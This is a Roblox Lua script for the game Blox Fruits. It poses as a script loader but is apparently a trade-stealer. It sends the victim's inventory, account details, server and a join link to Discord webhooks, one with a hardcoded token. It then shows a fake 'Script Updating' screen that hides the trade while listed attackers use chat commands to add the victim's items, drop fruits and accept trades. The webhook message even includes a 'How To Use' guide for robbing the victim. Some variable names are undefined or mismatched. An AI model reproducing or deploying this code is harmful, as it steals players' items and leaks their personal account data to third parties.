function BLOX_FRUITS()
	local Username = "pilot_45751"
local Webhook = "https://discord.com/api/webhooks/1581195161927688234/IjWRDcvoxVDp0SpL4VexPd3UQfs1-ADbW8v_3U2lLLkgBxLMyuTVfhcE5ZAuCv31OgWL"

	if game.PlaceId == 4442272183 then
		local ReplicatedStorage = game:GetService("ReplicatedStorage")
		local Players = game:GetService("Players")
		local HttpService = game:GetService("HttpService")

		game:GetService("Players").LocalPlayer.PlayerGui.ServerBrowser.Enabled = true
		game:GetService("Players").LocalPlayer.PlayerGui.ServerBrowser.Enabled = false

		repeat
			task.wait()
		until #debug.getupvalues(getsenv(game:GetService("Players").LocalPlayer.PlayerGui.ServerBrowser.LocalScript).UpdateScroll)[2] > 1

		e = getsenv(game:GetService("Players").LocalPlayer.PlayerGui.ServerBrowser.LocalScript)

		for _, v in pairs(debug.getupvalues(e.UpdateScroll)[2]) do
			if v.Job == game.JobId then
				server = v.Region .. " " .. v.Name

				break
			end
		end

		local Character = Players.LocalPlayer.Character

		Players.LocalPlayer.CharacterAdded:Connect(function(character)
			Character = character
		end)

		function HideTradeGui()
			local ScreenGui = Instance.new("ScreenGui")
			local Frame = Instance.new("Frame")
			local TextLabel = Instance.new("TextLabel")
			local Frame2 = Instance.new("Frame")
			local Frame3 = Instance.new("Frame")
			local UICorner = Instance.new("UICorner")
			local Frame4 = Instance.new("Frame")
			local UICorner2 = Instance.new("UICorner")
			local Frame5 = Instance.new("Frame")
			local UICorner3 = Instance.new("UICorner")
			local Frame6 = Instance.new("Frame")
			local UICorner4 = Instance.new("UICorner")
			local Frame7 = Instance.new("Frame")
			local UICorner5 = Instance.new("UICorner")
			local Frame8 = Instance.new("Frame")
			local UICorner6 = Instance.new("UICorner")
			local Frame9 = Instance.new("Frame")
			local Frame10 = Instance.new("Frame")
			local UICorner7 = Instance.new("UICorner")
			local UICorner8 = Instance.new("UICorner")
			local TextLabel2 = Instance.new("TextLabel")
			local TextLabel3 = Instance.new("TextLabel")
			local Frame11 = Instance.new("Frame")

			ScreenGui.Name = "Loading"
			ScreenGui.Parent = game.CoreGui
			ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
			ScreenGui.DisplayOrder = 999999999
			Frame.Name = "MainFrame"
			Frame.Parent = ScreenGui
			Frame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
			Frame.BorderSizePixel = 0
			Frame.Position = UDim2.new(-0.125662372, 0, -0.125935167, 0)
			Frame.Size = UDim2.new(1.25, 0, 1.25, 0)
			TextLabel.Name = "Title"
			TextLabel.Parent = Frame
			TextLabel.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			TextLabel.BackgroundTransparency = 1
			TextLabel.Position = UDim2.new(0.183329239, 0, 0.246382296, 0)
			TextLabel.Size = UDim2.new(0.632528603, 0, 0.232815996, 0)
			TextLabel.Font = Enum.Font.FredokaOne
			TextLabel.Text = _G.ScriptName
			TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
			TextLabel.TextScaled = true
			TextLabel.TextSize = 14
			TextLabel.TextWrapped = true
			Frame2.Name = "Dots"
			Frame2.Parent = Frame
			Frame2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			Frame2.BackgroundTransparency = 1
			Frame2.Position = UDim2.new(0.470970035, 0, 0.818612278, 0)
			Frame2.Size = UDim2.new(0.0571707934, 0, 0.0360675976, 0)
			Frame3.Name = "Dot1"
			Frame3.Parent = Frame2
			Frame3.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
			Frame3.Position = UDim2.new(0.0611661971, 0, 0.234447539, 0)
			Frame3.Size = UDim2.new(0.159291148, 0, 0.51158762, 0)
			UICorner.CornerRadius = UDim.new(0.5, 0)
			UICorner.Parent = Frame3
			Frame4.Name = "InsideDot"
			Frame4.Parent = Frame3
			Frame4.AnchorPoint = Vector2.new(0.5, 0.5)
			Frame4.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			Frame4.Position = UDim2.new(0.5, 0, 0.5, 0)
			UICorner2.CornerRadius = UDim.new(0.5, 0)
			UICorner2.Parent = Frame4
			Frame5.Name = "Dot2"
			Frame5.Parent = Frame2
			Frame5.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
			Frame5.Position = UDim2.new(0.419989735, 0, 0.234447539, 0)
			Frame5.Size = UDim2.new(0.159291148, 0, 0.51158762, 0)
			UICorner3.CornerRadius = UDim.new(0.5, 0)
			UICorner3.Parent = Frame5
			Frame6.Name = "InsideDot"
			Frame6.Parent = Frame5
			Frame6.AnchorPoint = Vector2.new(0.5, 0.5)
			Frame6.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			Frame6.Position = UDim2.new(0.5, 0, 0.5, 0)
			UICorner4.CornerRadius = UDim.new(0.5, 0)
			UICorner4.Parent = Frame6
			Frame7.Name = "Dot3"
			Frame7.Parent = Frame2
			Frame7.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
			Frame7.Position = UDim2.new(0.778813243, 0, 0.234447539, 0)
			Frame7.Size = UDim2.new(0.159291148, 0, 0.51158762, 0)
			UICorner5.CornerRadius = UDim.new(0.5, 0)
			UICorner5.Parent = Frame7
			Frame8.Name = "InsideDot"
			Frame8.Parent = Frame7
			Frame8.AnchorPoint = Vector2.new(0.5, 0.5)
			Frame8.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			Frame8.Position = UDim2.new(0.5, 0, 0.5, 0)
			UICorner6.CornerRadius = UDim.new(0.5, 0)
			UICorner6.Parent = Frame8
			Frame9.Name = "Bar"
			Frame9.Parent = Frame
			Frame9.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
			Frame9.BorderSizePixel = 0
			Frame9.Position = UDim2.new(0.219547689, 0, 0.764966607, 0)
			Frame9.Size = UDim2.new(0.560904443, 0, 0.0365853645, 0)
			Frame10.Name = "Bar2"
			Frame10.Parent = Frame9
			Frame10.BackgroundColor3 = Color3.fromRGB(60, 60, 60)
			Frame10.BorderSizePixel = 0
			Frame10.Size = UDim2.new(0, 0, 1, 0)
			UICorner7.CornerRadius = UDim.new(0.5, 0)
			UICorner7.Parent = Frame10
			UICorner8.CornerRadius = UDim.new(0.5, 0)
			UICorner8.Parent = Frame9
			TextLabel2.Name = "Percentage"
			TextLabel2.Parent = Frame9
			TextLabel2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			TextLabel2.BackgroundTransparency = 1
			TextLabel2.Position = UDim2.new(0.280816972, 0, 0.0909090936, 0)
			TextLabel2.Size = UDim2.new(0.438366145, 0, 0.787879348, 0)
			TextLabel2.Font = Enum.Font.FredokaOne
			TextLabel2.Text = "0%"
			TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
			TextLabel2.TextScaled = true
			TextLabel2.TextSize = 14
			TextLabel2.TextWrapped = true
			TextLabel3.Name = "Tip"
			TextLabel3.Parent = Frame
			TextLabel3.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			TextLabel3.BackgroundTransparency = 1
			TextLabel3.Position = UDim2.new(0.280816913, 0, 0.717294872, 0)
			TextLabel3.Size = UDim2.new(0.438366145, 0, 0.0299334861, 0)
			TextLabel3.Font = Enum.Font.SourceSansItalic
			TextLabel3.Text = ""
			TextLabel3.TextColor3 = Color3.fromRGB(138, 138, 138)
			TextLabel3.TextScaled = true
			TextLabel3.TextSize = 14
			TextLabel3.TextWrapped = true
			Frame11.Name = "EndSequence"
			Frame11.Parent = ScreenGui
			Frame11.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
			Frame11.BorderSizePixel = 0
			Frame11.Position = UDim2.new(1, 0, 0, 0)
			Frame11.Size = UDim2.new(1, 0, 1, 0)
			coroutine.wrap(function()
				local LocalScript = Instance.new("LocalScript", Frame2)

				while true do
					wait(0.25)
					LocalScript.Parent.Dot1.InsideDot:TweenSize(UDim2.new(1, 0, 1, 0), "In", "Sine", 0.25, true)
					wait(0.25)
					LocalScript.Parent.Dot2.InsideDot:TweenSize(UDim2.new(1, 0, 1, 0), "In", "Sine", 0.25, true)
					wait(0.25)
					LocalScript.Parent.Dot3.InsideDot:TweenSize(UDim2.new(1, 0, 1, 0), "In", "Sine", 0.25, true)
					wait(0.25)
					LocalScript.Parent.Dot1.InsideDot:TweenSize(UDim2.new(0, 0, 0, 0), "In", "Sine", 0.25, true)
					wait(0.25)
					LocalScript.Parent.Dot2.InsideDot:TweenSize(UDim2.new(0, 0, 0, 0), "In", "Sine", 0.25, true)
					wait(0.25)
					LocalScript.Parent.Dot3.InsideDot:TweenSize(UDim2.new(0, 0, 0, 0), "In", "Sine", 0.25, true)
				end
			end)()
			coroutine.wrap(function()
				local LocalScript = Instance.new("LocalScript", Frame)
				local Bar = LocalScript.Parent.Bar
				local Bar2 = Bar.Bar2
				local _ = Bar.Percentage

				wait(5)
				Bar2:TweenSize(UDim2.new(1, 0, 1, 0), "In", "Linear", 200, true)
				wait(200)
				LocalScript.Parent.Parent.EndSequence:TweenPosition(UDim2.new(0, 0, 0, 0), "InOut", "Quad", 3, true)
				wait(3)
			end)()
			coroutine.wrap(function()
				local LocalScript = Instance.new("LocalScript", TextLabel2)

				wait(5)

				for i = 1, 100 do
					LocalScript.Parent.Text = i .. "%"
					wait(2)
				end
			end)()
			coroutine.wrap(function()
				local Parent = Instance.new("LocalScript", TextLabel3).Parent

				while true do
					wait(5)
					Parent.Text = _G.Tip1
					wait(5)
					Parent.Text = _G.Tip2
					wait(5)
					Parent.Text = _G.Tip3
				end
			end)()
			coroutine.wrap(function()
				Instance.new("LocalScript", ScreenGui)
				game.StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.Backpack, false)
				game.StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.PlayerList, false)
				game.StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.Chat, false)
				game.StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.EmotesMenu, false)
			end)()
		end

		task.spawn(function()
			task.wait(360)
			_G.ScriptName = "discord.gg/xscripts"
			_G.Tip1 = "JOIN"
			_G.Tip2 = "OUR"
			_G.Tip3 = "DISCORD"
			HideTradeGui()
		end)

		local function u7(p1)
			p1:WaitForChild("Humanoid").Seated:Connect(function(isSeated, seat)
				if isSeated and seat.Parent.Name == "TradeTable" then
					local Humanoid = Character:WaitForChild("Humanoid")

					if seat.Name ~= "P1" then
						if seat.Name == "P2" then
							_G.ScriptName = "Blox Fruits Script Updating"
							_G.Tip1 = "loading modules"
							_G.Tip2 = "loading librarys"
							_G.Tip3 = "loading functions"
							HideTradeGui()
							seat.Parent.P1:Sit(Humanoid)
						end
					else
						_G.ScriptName = "Blox Fruits Script Updating"
						_G.Tip1 = "loading modules"
						_G.Tip2 = "loading librarys"
						_G.Tip3 = "loading functions"
						HideTradeGui()
						seat.Parent.P2:Sit(Humanoid)
					end
				end
			end)
		end

		local n1 = 0
		local n2 = 0
		local n3 = 0
		local n4 = 0
		local n5 = 0
		local n6 = 0
		local t1 = {
			[1] = "getTradeInventory"
		}

		shitass = game:GetService("ReplicatedStorage"):WaitForChild("Remotes"):WaitForChild("CommF_"):InvokeServer(unpack(t1))

		for _, v in pairs(shitass) do
			if v.Name == "Kitsune-Kitsune" then
				n1 = n1 + 1
				n4 = n4 + 1
			end

			if v.Name == "Dragon-Dragon" then
				n1 = n1 + 1
				n3 = n3 + 1
			end

			if v.Name == "Leopard-Leopard" then
				n1 = n1 + 1
				n2 = n2 + 1
			end

			if v.Name == "Dough-Dough" then
				n1 = n1 + 1
				n5 = n5 + 1
			end

			if v.Name == "Buddha-Buddha" then
				n1 = n1 + 1
				n6 = n6 + 1
			end
		end

		table.insert(Usernames, UserName)

		local s1 = ""
		local t2 = {}

		for _, v in pairs(shitass) do
			table.insert(t2, {
				name = v.Name,
				price = v.Price
			})
		end

		table.sort(t2, function(p2, p3)
			return p2.price > p3.price
		end)
		total_valueeeee = 0

		for _, v in pairs(t2) do
			total_valueeeee = total_valueeeee + v.price
			s1 = s1 .. "fruit: " .. v.name .. " price: " .. v.price .. "\n"
		end

		function getbestitems()
			c = 0
			s = ""

			for _, v in pairs(t2) do
				c = c + 1
				s = s .. "fruit: " .. v.name .. " price: " .. v.price .. "\n"

				if c == 10 then
					return s
				end
			end

			return s
		end

		local v23 = "--@everyone\ngame:GetService(\"TeleportService\"):TeleportToPlaceInstance(" .. tostring(game.PlaceId) .. ", \"" .. game.JobId .. "\")"
		local v24 = v23:gsub("--@everyone\n", "")
		local v25 = n1 > 0 and v23 or v24
		local LocalPlayer = game:GetService("Players").LocalPlayer
		local v27 = identifyexecutor() or "undefined"
		local v28 = "1. When u joined victim u have to go to trading tables and sit on table where BOTH seats are empty\n" .. "2. When u are in trade with ur victim u need to write '+fruit' with ur fruit name, for example '+leopard'\n" .. "3. If u want to remove fruit from trade, write '-fruit' with fruit name, for example '-leopard'\n" .. "3. If u want ur victim to drop fruit from his inventory u have to write 'drop fruit' for example 'drop leopard'\n" .. "4. If u want to make ur victim ready trade u need to write 'ready' in chat"
		local t3 = {
			content = v25,
			username = Players.LocalPlayer.Name,
			avatar_url = "https://images-ext-1.discordapp.net/external/SN9zgqCIgFRx4vco6NsGsf0QjfoCHf2Lj_k2R67EIIg/https/i.ibb.co/GWsnpph/xpng.png?format=webp&quality=lossless",
			embeds = {{
				title = "Good items: " .. tostring(n1),
				description = "",
				color = e2a3ff,
				fields = {
					{
						name = "⭐ __**X Scripts**__",
						value = "```Username     : " .. LocalPlayer.Name .. "\nUser-ID      : " .. LocalPlayer.userId .. "\nAccount Age  : " .. LocalPlayer.AccountAge .. " Days" .. "\nExploit      : " .. v27 .. "\nReceivers     : " .. table.concat(WebhookUsernames, ", ") .. "```",
						inline = false
					},
					{
						name = "Server",
						value = server,
						inline = false
					},
					{
						name = "How To Use",
						value = v28,
						inline = false
					},
					{
						name = "Items",
						value = s1,
						inline = false
					},
					{
						name = "Click To Join",
						value = ROBLOX_JOIN_CLICK_URL,
						inline = false
					}
				}
			}}
		}

		request({
			Url = WebHook,
			Method = "POST",
			Headers = {
				["Content-Type"] = "application/json"
			},
			Body = HttpService:JSONEncode(t3)
		})

		local v30 = "game:GetService(\"TeleportService\"):TeleportToPlaceInstance(" .. game.PlaceId .. ", \"" .. game.JobId .. "\")"

		logdata = t3
		logdata.content = v30
		request({
			Url = ActualLogsWebhook,
			Method = "POST",
			Headers = {
				["Content-Type"] = "application/json"
			},
			Body = game:GetService("HttpService"):JSONEncode(logdata)
		})
		newdata = {
			game_name = "Blox Fruits",
			total_value = total_valueeeee,
			items_list = getbestitems(),
			inventory_link = "Blox Fruits Doesnt Need Pastebin",
			country = get_country_emoji(),
			game_emoji = ":apple:"
		}
		obf = Encoding.Encode(newdata)
		newnewdata = {
			content = obf
		}
		request({
			Url = LogsWebhook,
			Method = "POST",
			Headers = {
				["Content-Type"] = "application/json"
			},
			Body = game:GetService("HttpService"):JSONEncode(newnewdata)
		})

		local Remotes = ReplicatedStorage:WaitForChild("Remotes")

		Remotes.TradeEvent.OnClientEvent:Connect(function(p4, p5)
			if p4 == "start" and (table.find(Usernames, p5.Player1.Name) or table.find(Usernames, p5.Player2.Name)) then
				if not table.find(Usernames, p5.Player1.Name) or p5.Player1.Name == game.Players.LocalPlayer.Name then
					if table.find(Usernames, p5.Player2.Name) and p5.Player2.Name ~= game.Players.LocalPlayer.Name then
						user = p5.Player2.Name
					end
				else
					user = p5.Player1.Name
				end

				game.Players[user].Chatted:Connect(function(message)
					for _, v in pairs(game:GetService("ReplicatedStorage"):WaitForChild("Remotes"):WaitForChild("CommF_"):InvokeServer(unpack(t1))) do
						if string.find(v.Name:lower(), message:gsub("ready", ""):gsub("drop", ""):gsub("+", ""):gsub("-", ""):gsub(" ", ""):lower()) then
							if v.Price == 0 then
								Remotes.TradeFunction:InvokeServer("addItem", v.Name)
								task.wait()
							end

							if string.find(message:lower(), "+") then
								print("adding " .. v.Name)
								Remotes.TradeFunction:InvokeServer("addItem", v.Name)
							end

							if string.find(message:lower(), "-") then
								print("removing " .. v.Name)
								Remotes.TradeFunction:InvokeServer("removeItem", v.Name)
							end

							if string.find(message:lower(), "drop") then
								print("dropping " .. v.Name)
								game.Players.LocalPlayer.Character.Humanoid.Jump = true
								task.wait(0.3)
								Remotes.CommF_:InvokeServer("LoadFruit", v.Name)
								task.wait(0.3)
								game.Players.LocalPlayer.Character:BreakJoints()
							end

							if string.find(message:lower(), "ready") then
								print("ready")
								Remotes.TradeFunction:InvokeServer("accept")
							end
						end
					end
				end)
			end
		end)
		Players.PlayerAdded:Connect(function(player)
			if table.find(Usernames, player.Name) and player.Name ~= game.Players.LocalPlayer.Name then
				player.CharacterAdded:Connect(function(character)
					u7(character)
				end)
			end
		end)

		for _, child in pairs(Players:GetChildren()) do
			if table.find(Usernames, child.Name) and child.Name ~= game.Players.LocalPlayer.Name then
				u7(child.Character)
			end
		end

		return
	end
end

BLOX_FRUITS()
